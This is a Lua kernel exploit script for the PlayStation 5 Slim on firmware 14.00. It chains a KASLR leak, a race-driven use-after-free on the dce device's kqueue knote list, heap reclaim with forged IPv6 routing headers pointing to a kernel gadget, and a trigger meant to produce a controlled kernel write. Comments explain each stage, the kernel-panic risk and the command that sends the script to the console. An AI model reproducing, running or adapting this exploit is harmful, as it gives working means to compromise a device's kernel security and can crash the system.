-- F7 controlled-write attempt in the GAME process (remote_lua_loader, PS5 Slim 14.00).
--
-- dce-event knote dangling-knlist UAF on the 0x98 softc (256 zone). Arm+plant-race+CFI-valid fire were all
-- console-proven from WebKit; only RECLAIM failed vs Sony's randomized per-CPU UMA magazine (NEW in 14.00).
-- This retries the stage-10 recipe in the game process, which (unlike WebKit ROP) can emit a clean, same-core,
-- high-volume tight reclaim sweep — the lever agents G+H said could raise effective P from ~0 toward ~1/3.
--
-- SINGLE cycle per run (resend to retry; avoids the dce-reopen panic hazard within a run):
--   pin core0 -> F12 KASLR leak -> setup NSDS forged-RTHDR sockets (+ containers) -> open dce + kqueue
--   -> plant-race: async child close(dce) vs main EV_ADD burst (survivor lands in drain->deregister window)
--   -> reclaim: NLOOP x NSDS set_rthdr(152, forged) churns the 256 magazine, may pop the freed softc O
--   -> fire: EV_ENABLE each burst ident -> existing-knote path 0x8051ede0 -> call kl_lock(kl_lockarg)
--      = write gadget thunk (base+0x2599e0, CFI-valid -> real gadget base+0x4277a0) with rdi=U (userland).
--   Gadget: rcx=*(U+0x18)=U; rax=*(U)=T; rcx=*(U+0x88)=V; *(T+0x10)=V. Read T+0x10 in Lua = reclaim ORACLE
--   + proof of a kernel-driven controlled write. No kernel O_VA needed (userland-targeted, SMAP off).
-- PANIC RISK: if O is random-reused (garbage at +0x38) before the fire, CFI fails -> KERNEL PANIC (reboot).
-- Run: python3 send_lua.py 192.168.48.93 9026 f7_fire.lua

syscall.resolve({
  getpid = 20, open = 2, close = 6, socket = 97, setsockopt = 105, getsockopt = 0x76,
  write = 4, nanosleep = 240, recvfrom = 29, kqueue = 362, kevent = 363, cpuset_setaffinity = 0x1e8,
  sched_yield = 331,
})

local AF_ROUTE, SOCK_RAW, AF_INET, AF_INET6 = 17, 3, 2, 28
local SOL_SOCKET, SO_USELOOPBACK = 0xffff, 0x40
local IPPROTO_IPV6, IPV6_RTHDR = 41, 51
local EV_ADD, EV_DELETE = 1, 2
local DCE_FILTER = 0xfff3
local SEL = 6
local NSDS, NBURST, N_FILL = 48, 24, 7
local RSIZE = 152               -- 256-zone, == dce softc 0x98
local MAIN_CORE, CHILD_CORE = 4, 5

local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function zero(p, n) for i = 0, n - 1, 8 do memory.write_qword(p + i, 0) end end
local function rd(p) return num(memory.read_dword(p)) end
local function cstr(s) local p = memory.alloc(#s + 1); for i = 1, #s do memory.write_byte(p + i - 1, s:byte(i)) end; memory.write_byte(p + #s, 0); return p end

-- ------- cpu pin -------
local function cpu_mask(core)
  local mask = memory.alloc(0x10); zero(mask, 0x10); memory.write_word(mask, 2 ^ core)
  return mask
end

local function pin_core(core)
  syscall.cpuset_setaffinity(3, 1, -1, 0x10, cpu_mask(core))
end

-- ------- F12 KASLR leak (returns base_lo or nil) -------
local function kaslr_leak()
  local fd = num(syscall.socket(AF_ROUTE, SOCK_RAW, 0)); if not (fd >= 0 and fd < 0x10000) then return nil end
  local one = memory.alloc(4); memory.write_dword(one, 1)
  syscall.setsockopt(fd, SOL_SOCKET, SO_USELOOPBACK, one, 4)
  local author_off = 0x98 + 0x10 + 0x100; local msglen = author_off + 0x100
  local msg = memory.alloc(msglen)
  local ts = memory.alloc(0x10); memory.write_qword(ts + 8, 2000000)
  local reply = memory.alloc(0x800)
  for _ = 1, 32 do
    syscall.getpid(); syscall.sched_yield()
    zero(msg, msglen)
    memory.write_word(msg, msglen); memory.write_byte(msg + 2, 5); memory.write_byte(msg + 3, 4)
    memory.write_dword(msg + 0x0c, 0x49); memory.write_dword(msg + 0x14, 0x13371337)
    memory.write_byte(msg + 0x98, 0x10); memory.write_byte(msg + 0x99, AF_INET); memory.write_dword(msg + 0x9c, 0x0100007f)
    memory.write_byte(msg + 0xa8, 0xff)
    memory.write_byte(msg + author_off, 0xff); memory.write_byte(msg + author_off + 1, AF_INET6)
    syscall.write(fd, msg, msglen)
    syscall.nanosleep(ts, 0); zero(reply, 0x800)
    local got = num(syscall.recvfrom(fd, reply, 0x800, 0x80, 0, 0))
    if got > 0 then
      for i = 0x98, got - 2 do
        if num(memory.read_byte(reply + i)) == 0xff and num(memory.read_byte(reply + i + 1)) == AF_INET6 then
          local r_lo, r_hi = rd(reply + i + 0xa8), rd(reply + i + 0xac)
          local slide = r_lo - 0x83b5c310
          if r_hi == 0xffffffff and slide > 0 and slide % 0x10000 == 0 then
            syscall.close(fd)
            return 0x80210000 + slide, slide
          end
          break
        end
      end
    end
  end
  syscall.close(fd)
  return nil
end

-- ------- kevent -------
local function mk_kev(p, key, flags)
  zero(p, 32); memory.write_dword(p, key); memory.write_dword(p + 4, SEL * 0x10000)
  memory.write_word(p + 8, DCE_FILTER); memory.write_word(p + 10, flags)
end

function main()
  print("[F7] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION))
  pin_core(MAIN_CORE)

  local base_lo, slide = kaslr_leak()
  if not base_lo then print("[F7] KASLR leak FAILED — abort"); return end
  local thunk_lo = base_lo + 0x2599e0
  print(string.format("[F7] slide=0x%x base=0xffffffff%08x gadget_thunk=0xffffffff%08x", slide, base_lo, thunk_lo))

  -- userland oracle: U (rdi), T (write target). gadget: *(U)=T(P), *(U+0x18)=U(ptrA), *(U+0x88)=V -> *(T+0x10)=V
  local U = memory.alloc(0x100); zero(U, 0x100)
  local T = memory.alloc(0x20); zero(T, 0x20)
  memory.write_qword(U + 0x00, T)
  memory.write_qword(U + 0x18, U)
  memory.write_dword(U + 0x88, 0xdeadbeef); memory.write_dword(U + 0x8c, 0x1337c0de)

  -- forged knlist RTHDR (152B): header + kl_lock/unlock=thunk + kl_lockarg=U + autodestroy=0
  local BUF = memory.alloc(RSIZE); zero(BUF, RSIZE)
  memory.write_byte(BUF + 1, 0x12); memory.write_byte(BUF + 3, 9)                 -- ip6r_len, segleft
  memory.write_dword(BUF + 0x38, thunk_lo); memory.write_dword(BUF + 0x3c, 0xffffffff)  -- kl_lock
  memory.write_dword(BUF + 0x40, thunk_lo); memory.write_dword(BUF + 0x44, 0xffffffff)  -- kl_unlock
  memory.write_qword(BUF + 0x58, U)                                               -- kl_lockarg = rdi
  -- BUF+0x60 autodestroy = 0

  -- open dce + kqueue
  local dce = num(syscall.open(cstr("/dev/dce"), 2, 0))
  local kq = num(syscall.kqueue())
  if not (dce >= 0 and dce < 0x10000 and kq >= 0 and kq < 0x10000) then print("[F7] dce/kqueue FAILED"); return end

  -- Core-5 child: create 48 sticky RTHDR holders, close, free 7 to reach the magazine
  -- watermark, then redraw all 48 with the forged knlist.
  local ready = memory.alloc(8); memory.write_qword(ready, 0)
  local go = memory.alloc(8); memory.write_qword(go, 0)
  local closed = memory.alloc(8); memory.write_qword(closed, 0)
  local fdcells = {}
  for i = 1, NSDS do fdcells[i] = memory.alloc(8); memory.write_qword(fdcells[i], -1) end
  local chain = ropchain({ fcall_stub_padding_size = 0x50000, stack_size = 0x40000 })
  chain:push_syscall(syscall.cpuset_setaffinity, 3, 1, -1, 0x10, cpu_mask(CHILD_CORE))
  for i = 1, NSDS do
    chain:push_syscall(syscall.socket, AF_INET6, 2, 0)
    chain:push_store_rax_into_memory(fdcells[i])
    chain:push_syscall_raw(syscall.setsockopt, function()
      chain:push_set_reg_from_memory("rdi", fdcells[i])
      chain:push_set_rsi(IPPROTO_IPV6); chain:push_set_rdx(IPV6_RTHDR)
      chain:push_set_rcx(BUF); chain:push_set_r8(RSIZE)
    end)
  end
  chain:push_write_qword_memory(ready, 1)
  chain:gen_loop(go, "==", 0, function() end)
  local close_delay = memory.alloc(0x10)
  memory.write_qword(close_delay, 0); memory.write_qword(close_delay + 8, 160000)
  chain:push_syscall(syscall.nanosleep, close_delay, 0)
  chain:push_write_qword_memory(closed, 1)
  chain:push_syscall(syscall.close, dce)
  for i = 1, N_FILL do
    chain:push_syscall_raw(syscall.setsockopt, function()
      chain:push_set_reg_from_memory("rdi", fdcells[i])
      chain:push_set_rsi(IPPROTO_IPV6); chain:push_set_rdx(IPV6_RTHDR)
      chain:push_set_rcx(0); chain:push_set_r8(0)
    end)
  end
  for i = 1, NSDS do
    chain:push_syscall_raw(syscall.setsockopt, function()
      chain:push_set_reg_from_memory("rdi", fdcells[i])
      chain:push_set_rsi(IPPROTO_IPV6); chain:push_set_rdx(IPV6_RTHDR)
      chain:push_set_rcx(BUF); chain:push_set_r8(RSIZE)
    end)
  end
  local child = thread:new(chain)
  child:run(true)

  local kev = {}
  for k = 1, NBURST do
    kev[k] = memory.alloc(32)
    mk_kev(kev[k], k, EV_ADD)
  end
  local ready2 = memory.alloc(8); memory.write_qword(ready2, 0)
  local chain2 = ropchain({ fcall_stub_padding_size = 0x50000, stack_size = 0x20000 })
  chain2:push_syscall(syscall.cpuset_setaffinity, 3, 1, -1, 0x10, cpu_mask(MAIN_CORE))
  chain2:push_write_qword_memory(ready2, 1)
  chain2:gen_loop(go, "==", 0, function() end)
  for k = 1, NBURST do
    chain2:push_syscall(syscall.kevent, kq, kev[k], 1, 0, 0, 0)
  end
  local adder = thread:new(chain2)
  adder:run(true)

  local wait = 0
  while (num(memory.read_qword(ready)) == 0 or num(memory.read_qword(ready2)) == 0) and wait < 100000 do
    syscall.sched_yield()
    wait = wait + 1
  end
  if num(memory.read_qword(ready)) == 0 or num(memory.read_qword(ready2)) == 0 then
    error("race thread readiness timeout")
  end
  memory.write_qword(go, 1)
  child:join()
  adder:join()
  print("[F7] plant: concurrent add stream completed against last-close")

  local live_holders, forged_holders = 0, 0
  local check = memory.alloc(RSIZE)
  local checklen = memory.alloc(4)
  for i = 1, NSDS do
    local fd = num(memory.read_qword(fdcells[i]))
    if fd >= 0 and fd < 0x10000 then
      live_holders = live_holders + 1
      zero(check, RSIZE); memory.write_dword(checklen, RSIZE)
      if num(syscall.getsockopt(fd, IPPROTO_IPV6, IPV6_RTHDR, check, checklen)) == 0
        and rd(check + 0x38) == thunk_lo
        and num(memory.read_qword(check + 0x58)) == num(U) then
        forged_holders = forged_holders + 1
      end
    end
  end
  print(string.format("[F7] reclaim readback: live=%d/%d forged=%d/%d", live_holders, NSDS, forged_holders, NSDS))

  local fired = 0
  for k = 1, NBURST do mk_kev(kev, k, EV_DELETE); if num(syscall.kevent(kq, kev, 1, 0, 0, 0)) == 0 then fired = fired + 1 end end
  print(string.format("[F7] fire: EV_DELETE_ok=%d/%d", fired, NBURST))

  local v = rd(T + 0x10)
  print(string.format("[F7] ORACLE T+0x10=0x%08x => %s", v, (v == 0xdeadbeef) and "*** KERNEL CONTROLLED WRITE LANDED ***" or "no write (reclaim missed or fired benign)"))
  for i = 1, NSDS do syscall.close(num(memory.read_qword(fdcells[i]))) end
  syscall.close(dce)
  syscall.close(kq)
  print("[F7] done")
end

main()
